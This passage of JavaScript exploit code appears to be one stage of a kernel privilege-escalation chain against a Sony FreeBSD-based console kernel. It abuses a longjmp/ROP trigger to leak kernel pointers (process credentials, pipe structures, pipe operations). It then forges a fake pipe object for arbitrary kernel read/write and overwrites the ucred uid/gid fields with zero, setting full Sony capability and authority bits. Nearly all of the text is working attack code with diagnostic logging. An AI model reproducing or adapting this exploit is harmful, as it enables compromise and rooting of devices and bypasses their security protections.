if ((p12fdProc >> 48n) !== 0xffffn) { if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; } verdict('P12FD_PROC_BAD', 'fail'); return; }
// Stage 5: proc+0x40 p_ucred, proc+0x48 p_fd, filedesc+0x00 ofiles.
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdProc + 0x40n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdPucLoRaw = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdProc + 0x43n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdPuc3Raw = stage_view.getUint32(RESULT_OFF, true);
const p12fdProcUcred = p12fdRecon(p12fdPucLoRaw, p12fdPuc3Raw);
probePost('p12fd-ucred', `proc_ucred=0x${p12fdProcUcred.toString(16)}|fcred=0x${p12fdFcred.toString(16)}|match=${p12fdProcUcred === p12fdFcred ? 1 : 0}`);
if (p12fdProcUcred !== p12fdFcred) {
  if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
  verdict(`P12FD_UCRED_MISMATCH|proc_ucred=0x${p12fdProcUcred.toString(16)}|fcred=0x${p12fdFcred.toString(16)}`, 'fail');
  return;
}
// p_fd read removed: reading proc+0x48 corrupts the live proc->p_fd pointer
// (f_count overlaps p_fd byte4..7 / byte7) for the duration of fget_unlocked.
// It is not needed for the pipe-object fake-file path.
// p_fd->fd_files cannot be read with the fake-file F_GETFL primitive:
// its f_count would overlap the live p_fd->fd_files pointer itself, corrupting
// the value the kernel reloads mid-fget_unlocked. Pivot to pipe objects instead:
// leak pipe_peer -> pipe_buffer.buffer (a kernel KVA buffer we can fill via write),
// plus pipeops and pipe_pair for a fake-file/fake-pipe R/W stage.
// Inline sanity read after ucred: same trigger context (no loop/helper),
// known-safe target proc+0x40. If this panics, trigger state is broken.
probePost('p12fd-postucred-pre', `k1=${k1Count}`);
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdProc + 0x40n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdPostDiagRaw = stage_view.getUint32(RESULT_OFF, true);
const p12fdPostDiagLo = p12fdDecPtrLow(p12fdPostDiagRaw);
const p12fdFcredLo = Number(p12fdFcred & 0xffffffffn) >>> 0;
probePost('p12fd-postucred-diag', `k1=${k1Count}|raw=0x${hex32(p12fdPostDiagRaw)}|lo=0x${hex32(p12fdPostDiagLo)}|fcredLo=0x${hex32(p12fdFcredLo)}|ok=${p12fdPostDiagLo === p12fdFcredLo ? 1 : 0}`);
if (p12fdPostDiagLo !== p12fdFcredLo) {
  if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
  verdict('P12FD_POSTUCRED_DIAG_FAIL', 'fail');
  return;
}
// Second identical inline known-safe read: if this panics, the problem is
// trigger/read ordinal state, not the pipe_peer target.
probePost('p12fd-postucred2-pre', `k1=${k1Count}`);
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdProc + 0x40n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdPostDiag2Raw = stage_view.getUint32(RESULT_OFF, true);
const p12fdPostDiag2Lo = p12fdDecPtrLow(p12fdPostDiag2Raw);
probePost('p12fd-postucred2-diag', `k1=${k1Count}|raw=0x${hex32(p12fdPostDiag2Raw)}|lo=0x${hex32(p12fdPostDiag2Lo)}|fcredLo=0x${hex32(p12fdFcredLo)}|ok=${p12fdPostDiag2Lo === p12fdFcredLo ? 1 : 0}`);
if (p12fdPostDiag2Lo !== p12fdFcredLo) {
  if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
  verdict('P12FD_POSTUCRED2_DIAG_FAIL', 'fail');
  return;
}
// IMPORTANT: triggerK1 must be called at the same JS/C stack depth as the
// original setjmp/longjmp triggers. Do not wrap it in a helper function; run
// the pointer reads in this top-level loop instead.
let p12fdPipePeer = null, p12fdPipeBuf = null, p12fdPipeOps = null, p12fdPipePair = null;
const p12fdSpin = (ms) => { const p12fdUntil = Date.now() + ms; while (Date.now() < p12fdUntil) {} };
// ---- pipe_peer at pipe+0xE0: safe low32 read ----
// f_count at P+4 (pipe+0xE4) is high32 of the peer pointer (= same heap
// high32 as pipePtr, nonzero/not ffffffff). Avoid the high32 read at P+4
// whose f_count would be pipe_pair low32.
const p12fdP = p12fdPipePtr + 0xe0n;
  // Known-safe diagnostic read: same trigger call-site shape as the pipe read,
  // shape as the pipe read, but target proc+0x40 (already proven safe twice).
  p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdProc + 0x40n));
  triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
  seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
  triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  const p12fdBlockDiagRaw = stage_view.getUint32(RESULT_OFF, true);
  const p12fdBlockDiagLo = p12fdDecPtrLow(p12fdBlockDiagRaw);
  probePost('p12fd-peer-diag3', `k1=${k1Count}|raw=0x${hex32(p12fdBlockDiagRaw)}|lo=0x${hex32(p12fdBlockDiagLo)}|fcredLo=0x${hex32(p12fdFcredLo)}|ok=${p12fdBlockDiagLo === p12fdFcredLo ? 1 : 0}`);
  p12fdSpin(150);
  probePost('p12fd-peer-t0', `k1=${k1Count}|P=0x${p12fdP.toString(16)}`);
  p12fdSpin(150);
  probePost('p12fd-peer-t0b', `k1=${k1Count}|after_spin=1`);
  p12fdSpin(100);
  p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdP));
  probePost('p12fd-peer-t0c', `k1=${k1Count}|after_writeEntry=1`);
  p12fdSpin(100);
  triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  probePost('p12fd-peer-t1', `k1=${k1Count}`);
  p12fdSpin(150);
  p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  probePost('p12fd-peer-t2', `k1=${k1Count}`);
  p12fdSpin(150);
  p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
  seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
  triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  const p12fdPeerLoRaw = stage_view.getUint32(RESULT_OFF, true);
  const p12fdPeerLo = p12fdDecPtrLow(p12fdPeerLoRaw);
  probePost('p12fd-pipe-peer-lo-raw', `k1=${k1Count}|P=0x${p12fdP.toString(16)}|loRaw=0x${hex32(p12fdPeerLoRaw)}|lo=0x${hex32(p12fdPeerLo)}`);
  p12fdSpin(150);
  if (p12fdPeerLo !== 0) {
    p12fdPipePeer = (p12fdPipePtr & 0xffffffff00000000n) | BigInt(p12fdPeerLo);
    probePost('p12fd-pipe-peer', `k1=${k1Count}|mode=lo32|P=0x${p12fdP.toString(16)}|loRaw=0x${hex32(p12fdPeerLoRaw)}|ptr=0x${p12fdPipePeer.toString(16)}`);
    p12fdSpin(150);
  } else {
    probePost('p12fd-pipe-peer-UNSAFE', `P=0x${p12fdP.toString(16)}|lo=0x00000000`);
  }
  if (p12fdPipePeer === null || ((p12fdPipePeer >> 48n) !== 0xffffn) || ((p12fdPipePeer & 7n) !== 0n)) {
    if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
    verdict('P12FD_PIPE_PEER_FAIL', 'fail');
    return;
  }
// ---- pipe_buffer.buffer at peer+0x10: high3 at P+3 then low/shifted ----
const p12fdBufP = p12fdPipePeer + 0x10n;
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdBufP + 3n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdBufHiRaw = stage_view.getUint32(RESULT_OFF, true);
const p12fdBufHiWord = p12fdDec(p12fdBufHiRaw);
const p12fdBufHp3 = p12fdByte(p12fdBufHiWord, 0), p12fdBufHp4 = p12fdByte(p12fdBufHiWord, 1), p12fdBufHp5 = p12fdByte(p12fdBufHiWord, 2), p12fdBufHp6 = p12fdByte(p12fdBufHiWord, 3);
const p12fdBufHigh32 = ((0xff << 24) | (p12fdBufHp6 << 16) | (p12fdBufHp5 << 8) | p12fdBufHp4) >>> 0;
probePost('p12fd-pipe-buf-hi-raw', `k1=${k1Count}|P=0x${p12fdBufP.toString(16)}|hiRaw=0x${hex32(p12fdBufHiRaw)}|hiWord=0x${hex32(p12fdBufHiWord)}|high32=0x${hex32(p12fdBufHigh32)}`);
p12fdSpin(150);
if (p12fdBufHigh32 !== 0xffffffff && p12fdBufHigh32 !== 0) {
  p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdBufP));
  triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
  seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
  triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  var p12fdBufLoRaw = stage_view.getUint32(RESULT_OFF, true);
  var p12fdBufLo = p12fdDecPtrLow(p12fdBufLoRaw);
  var p12fdBufH3 = p12fdDecHigh3(p12fdBufHiRaw, p12fdByte(p12fdBufLo, 3));
  p12fdPipeBuf = p12fdJoin(p12fdBufLo, p12fdBufH3);
  probePost('p12fd-pipe-buf', `k1=${k1Count}|mode=aligned|P=0x${p12fdBufP.toString(16)}|hiRaw=0x${hex32(p12fdBufHiRaw)}|loRaw=0x${hex32(p12fdBufLoRaw)}|ptr=0x${p12fdPipeBuf.toString(16)}`);
  p12fdSpin(150);
} else if (p12fdBufHigh32 === 0xffffffff && p12fdBufHiWord !== 0xffffffff) {
  p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdBufP - 1n));
  triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
  seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
  triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  var p12fdBufShRaw = stage_view.getUint32(RESULT_OFF, true);
  var p12fdBufSh = p12fdDec(p12fdBufShRaw);
  var p12fdBufS0 = p12fdByte(p12fdBufSh, 1), p12fdBufS1 = p12fdByte(p12fdBufSh, 2), p12fdBufS2 = p12fdByte(p12fdBufSh, 3);
  var p12fdBufLoSyn = (p12fdBufS0 | (p12fdBufS1 << 8) | (p12fdBufS2 << 16) | (p12fdBufHp3 << 24)) >>> 0;
  p12fdPipeBuf = p12fdJoin(p12fdBufLoSyn, p12fdBufHiWord);
  probePost('p12fd-pipe-buf', `k1=${k1Count}|mode=shifted|P=0x${p12fdBufP.toString(16)}|hiRaw=0x${hex32(p12fdBufHiRaw)}|hiWord=0x${hex32(p12fdBufHiWord)}|shRaw=0x${hex32(p12fdBufShRaw)}|ptr=0x${p12fdPipeBuf.toString(16)}`);
  p12fdSpin(150);
} else {
  probePost('p12fd-pipe-buf-UNSAFE', `P=0x${p12fdBufP.toString(16)}|hiRaw=0x${hex32(p12fdBufHiRaw)}|hiWord=0x${hex32(p12fdBufHiWord)}|high32=0x${hex32(p12fdBufHigh32)}`);
  p12fdSpin(150);
}
if (p12fdPipeBuf === null || ((p12fdPipeBuf >> 48n) !== 0xffffn) || ((p12fdPipeBuf & 7n) !== 0n)) {
  if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
  verdict('P12FD_PIPE_BUF_FAIL', 'fail');
  return;
}
// ---- pipeops at file+0x08: high3 at P+3 then low/shifted ----
const p12fdOp2P = p12fdPipeFp + 8n;
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdOp2P + 3n));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdOp2HiRaw = stage_view.getUint32(RESULT_OFF, true);
const p12fdOp2HiWord = p12fdDec(p12fdOp2HiRaw);
const p12fdOp2Hp3 = p12fdByte(p12fdOp2HiWord, 0), p12fdOp2Hp4 = p12fdByte(p12fdOp2HiWord, 1), p12fdOp2Hp5 = p12fdByte(p12fdOp2HiWord, 2), p12fdOp2Hp6 = p12fdByte(p12fdOp2HiWord, 3);
const p12fdOp2High32 = ((0xff << 24) | (p12fdOp2Hp6 << 16) | (p12fdOp2Hp5 << 8) | p12fdOp2Hp4) >>> 0;
probePost('p12fd-pipe-ops-hi-raw', `k1=${k1Count}|P=0x${p12fdOp2P.toString(16)}|hiRaw=0x${hex32(p12fdOp2HiRaw)}|hiWord=0x${hex32(p12fdOp2HiWord)}|high32=0x${hex32(p12fdOp2High32)}`);
p12fdSpin(150);
if (p12fdOp2High32 !== 0xffffffff && p12fdOp2High32 !== 0) {
  p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdOp2P));
  triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
  seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
  triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  var p12fdOp2LoRaw = stage_view.getUint32(RESULT_OFF, true);
  var p12fdOp2Lo = p12fdDecPtrLow(p12fdOp2LoRaw);
  var p12fdOp2H3 = p12fdDecHigh3(p12fdOp2HiRaw, p12fdByte(p12fdOp2Lo, 3));
  p12fdPipeOps = p12fdJoin(p12fdOp2Lo, p12fdOp2H3);
  probePost('p12fd-pipe-ops', `k1=${k1Count}|mode=aligned|P=0x${p12fdOp2P.toString(16)}|hiRaw=0x${hex32(p12fdOp2HiRaw)}|loRaw=0x${hex32(p12fdOp2LoRaw)}|ptr=0x${p12fdPipeOps.toString(16)}`);
  p12fdSpin(150);
} else if (p12fdOp2High32 === 0xffffffff && p12fdOp2HiWord !== 0xffffffff) {
  p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdOp2P - 1n));
  triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
  seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
  triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  var p12fdOp2ShRaw = stage_view.getUint32(RESULT_OFF, true);
  var p12fdOp2Sh = p12fdDec(p12fdOp2ShRaw);
  var p12fdOp2S0 = p12fdByte(p12fdOp2Sh, 1), p12fdOp2S1 = p12fdByte(p12fdOp2Sh, 2), p12fdOp2S2 = p12fdByte(p12fdOp2Sh, 3);
  var p12fdOp2LoSyn = (p12fdOp2S0 | (p12fdOp2S1 << 8) | (p12fdOp2S2 << 16) | (p12fdOp2Hp3 << 24)) >>> 0;
  p12fdPipeOps = p12fdJoin(p12fdOp2LoSyn, p12fdOp2HiWord);
  probePost('p12fd-pipe-ops', `k1=${k1Count}|mode=shifted|P=0x${p12fdOp2P.toString(16)}|hiRaw=0x${hex32(p12fdOp2HiRaw)}|hiWord=0x${hex32(p12fdOp2HiWord)}|shRaw=0x${hex32(p12fdOp2ShRaw)}|ptr=0x${p12fdPipeOps.toString(16)}`);
  p12fdSpin(150);
} else {
  probePost('p12fd-pipe-ops-UNSAFE', `P=0x${p12fdOp2P.toString(16)}|hiRaw=0x${hex32(p12fdOp2HiRaw)}|hiWord=0x${hex32(p12fdOp2HiWord)}|high32=0x${hex32(p12fdOp2High32)}`);
  p12fdSpin(150);
}
if (p12fdPipeOps === null || ((p12fdPipeOps >> 48n) !== 0xffffn) || ((p12fdPipeOps & 7n) !== 0n)) {
  if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
  verdict('P12FD_PIPE_OPS_FAIL', 'fail');
  return;
}
// ---- pipe_pair at pipe+0xE8: safe low32 read ----
// f_count at P+4 (pipe+0xEC) is high32 of the pair pointer (heap-safe).
// For wpipe, pipe_peer == pipe_pair == pipepair base.
const p12fdPairP = p12fdPipePtr + 0xe8n;
p12fdWriteEntry(p12fdActive, p12fdReadOne(p12fdPairP));
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(92, p12fdHitFd, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fdPairLoRaw = stage_view.getUint32(RESULT_OFF, true);
const p12fdPairLo = p12fdDecPtrLow(p12fdPairLoRaw);
probePost('p12fd-pipe-pair-lo-raw', `k1=${k1Count}|P=0x${p12fdPairP.toString(16)}|loRaw=0x${hex32(p12fdPairLoRaw)}|lo=0x${hex32(p12fdPairLo)}`);
p12fdSpin(150);
if (p12fdPairLo !== 0) {
  p12fdPipePair = (p12fdPipePtr & 0xffffffff00000000n) | BigInt(p12fdPairLo);
  probePost('p12fd-pipe-pair', `k1=${k1Count}|mode=lo32|P=0x${p12fdPairP.toString(16)}|loRaw=0x${hex32(p12fdPairLoRaw)}|ptr=0x${p12fdPipePair.toString(16)}`);
  p12fdSpin(150);
} else {
  probePost('p12fd-pipe-pair-UNSAFE', `P=0x${p12fdPairP.toString(16)}|lo=0x00000000`);
}
if (p12fdPipePair === null || ((p12fdPipePair >> 48n) !== 0xffffn) || ((p12fdPipePair & 7n) !== 0n)) {
  if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
  verdict('P12FD_PIPE_PAIR_FAIL', 'fail');
  return;
}
const p12fdPipeObjInfo = `pid=0x${hex32(p12fdPid)}|pipeFp=0x${p12fdPipeFp.toString(16)}|pipe=0x${p12fdPipePtr.toString(16)}|peer=0x${p12fdPipePeer.toString(16)}|buf=0x${p12fdPipeBuf.toString(16)}|ops=0x${p12fdPipeOps.toString(16)}|pair=0x${p12fdPipePair.toString(16)}|proc=0x${p12fdProc.toString(16)}|proc_ucred=0x${p12fdProcUcred.toString(16)}|fcred=0x${p12fdFcred.toString(16)}|cred_match=${p12fdProcUcred === p12fdFcred ? 1 : 0}`;
probePost('p12fd-pipe-objs', p12fdPipeObjInfo);
// Stage 3: read ucred+4, patch uid/gid fields via fake pipe write, verify getuid/geteuid.
const p12PipeFakeOff = 0x12000;
const p12PipeReadOff = 0x12100;
const p12PipeWriteOff = 0x12500;
const p12PipeFakePipeOff = p12PipeFakeOff + 0x200;
const p12PipeBufAddr = p12fdPipeBuf;
const p12PipeFakeAddr = p12PipeBufAddr;
const p12PipeFakePipeAddr = p12PipeBufAddr + 0x200n;
const p12PipeCredAddr = p12fdFcred;
const p12PipeTargetAddr = p12PipeCredAddr + 4n; // cr_uid, cr_ruid, cr_svuid, cr_ngroups, cr_rgid, cr_svgid
for (let p12PipeI = 0; p12PipeI < 0x400; p12PipeI++) stage_raw[p12PipeFakeOff + p12PipeI] = 0;
stage_write64(stage_view, p12PipeFakeOff + 0x00, p12PipeFakePipeAddr);
stage_write64(stage_view, p12PipeFakeOff + 0x08, p12fdPipeOps);
stage_write64(stage_view, p12PipeFakeOff + 0x10, p12fdFcred);
stage_write64(stage_view, p12PipeFakeOff + 0x18, 0n);
stage_view.setUint32(p12PipeFakeOff + 0x20, 3, true);
stage_view.setUint32(p12PipeFakeOff + 0x24, 3, true);
stage_view.setUint32(p12PipeFakeOff + 0x28, 1, true);
stage_view.setUint32(p12PipeFakePipeOff + 0x00, 0x84, true);   // cnt: read 0x84 bytes of ucred from +4
stage_view.setUint32(p12PipeFakePipeOff + 0x04, 0x84, true);   // in
stage_view.setUint32(p12PipeFakePipeOff + 0x08, 0, true);      // out
stage_view.setUint32(p12PipeFakePipeOff + 0x0C, 0x4000, true); // size = PAGE_SIZE/SMALL_PIPE_SIZE
stage_write64(stage_view, p12PipeFakePipeOff + 0x10, p12PipeTargetAddr);
stage_write64(stage_view, p12PipeFakePipeOff + 0xE0, p12PipeFakePipeAddr); // peer = self
stage_write64(stage_view, p12PipeFakePipeOff + 0xE8, p12fdPipePair);       // pair
stage_view.setUint32(p12PipeFakePipeOff + 0xF0, 0, true);
stage_view.setUint32(p12PipeFakePipeOff + 0xF8, 1, true);
p12_frame(4, p12fdPWfd, stage.backing + p12PipeFakeOff, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12PipeWr = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fd-pipe-fake-wr', `wfd=${p12fdPWfd}|wr=0x${hex32(p12PipeWr)}|fake=0x${p12PipeFakeAddr.toString(16)}|pipe=0x${p12PipeFakePipeAddr.toString(16)}`);
p12fdSpin(150);
if (p12PipeWr !== 0x400) {
  if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
  verdict('P12FD_PIPE_FAKE_WRITE_FAIL|wr=0x' + hex32(p12PipeWr), 'fail');
  return;
}
p12fdWriteEntry(p12fdActive, p12PipeFakeAddr);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12fd-pipe-fake-forged', `fake=0x${p12PipeFakeAddr.toString(16)}|target=0x${p12PipeTargetAddr.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// read current ucred+4 (uid/gid + auth/caps/attrs fields)
p12_frame(3, p12fdHitFd, stage.backing + p12PipeReadOff, 0x84);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12PipeRd = stage_view.getUint32(RESULT_OFF, true);
const p12CredUid = stage_view.getUint32(p12PipeReadOff + 0x00, true);
const p12CredRuid = stage_view.getUint32(p12PipeReadOff + 0x04, true);
const p12CredNg = stage_view.getUint32(p12PipeReadOff + 0x0C, true);
probePost('p12fd-ucred-read', `rd=0x${hex32(p12PipeRd)}|uid=0x${hex32(p12CredUid)}|ruid=0x${hex32(p12CredRuid)}|ng=0x${hex32(p12CredNg)}|k1=${k1Count}`);
p12fdSpin(150);
// build 0x84 patch from ucred+4: zero uid/gid, preserve ngroups; set Sony auth/caps/attr
for (let p12PipeJ = 0; p12PipeJ < 0x84; p12PipeJ++) stage_raw[p12PipeWriteOff + p12PipeJ] = stage_raw[p12PipeReadOff + p12PipeJ];
stage_view.setUint32(p12PipeWriteOff + 0x00, 0, true); // cr_uid
stage_view.setUint32(p12PipeWriteOff + 0x04, 0, true); // cr_ruid
stage_view.setUint32(p12PipeWriteOff + 0x08, 0, true); // cr_svuid
stage_view.setUint32(p12PipeWriteOff + 0x10, 0, true); // cr_rgid
stage_view.setUint32(p12PipeWriteOff + 0x14, 0, true); // cr_svgid
stage_write64(stage_view, p12PipeWriteOff + 0x54, 0x4800000000000007n); // cr_sceAuthID (+0x58)
stage_write64(stage_view, p12PipeWriteOff + 0x5C, 0xffffffffffffffffn); // cr_sceCaps[0] (+0x60)
stage_write64(stage_view, p12PipeWriteOff + 0x64, 0xffffffffffffffffn); // cr_sceCaps[1] (+0x68)
stage_raw[p12PipeWriteOff + 0x7E] = stage_raw[p12PipeWriteOff + 0x7E] | 0x80; // cr_sceAttr (+0x82) bit7, jitshm policy predicate
stage_raw[p12PipeWriteOff + 0x7F] = stage_raw[p12PipeWriteOff + 0x7F] | 0x80; // cr_sceAttr (+0x83) bit7
p12_frame(4, p12fdHitFd, stage.backing + p12PipeWriteOff, 0x84);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12PipeWr2 = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fd-ucred-write', `wr2=0x${hex32(p12PipeWr2)}|target=0x${p12PipeTargetAddr.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// read back patched ucred+4.. and verify auth/caps persisted
p12_frame(3, p12fdHitFd, stage.backing + p12PipeReadOff, 0x84);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12PipeRd2 = stage_view.getUint32(RESULT_OFF, true);
const p12RbAuth = BigInt(stage_view.getUint32(p12PipeReadOff + 0x54, true)) | (BigInt(stage_view.getUint32(p12PipeReadOff + 0x58, true)) << 32n);
const p12RbCaps0 = BigInt(stage_view.getUint32(p12PipeReadOff + 0x5C, true)) | (BigInt(stage_view.getUint32(p12PipeReadOff + 0x60, true)) << 32n);
const p12RbCaps1 = BigInt(stage_view.getUint32(p12PipeReadOff + 0x64, true)) | (BigInt(stage_view.getUint32(p12PipeReadOff + 0x68, true)) << 32n);
probePost('p12fd-ucred-readback', `rd2=0x${hex32(p12PipeRd2)}|auth=0x${p12RbAuth.toString(16)}|caps0=0x${p12RbCaps0.toString(16)}|caps1=0x${p12RbCaps1.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// verify getuid(24) and geteuid(25)
p12_frame(24, 0, 0, 0);
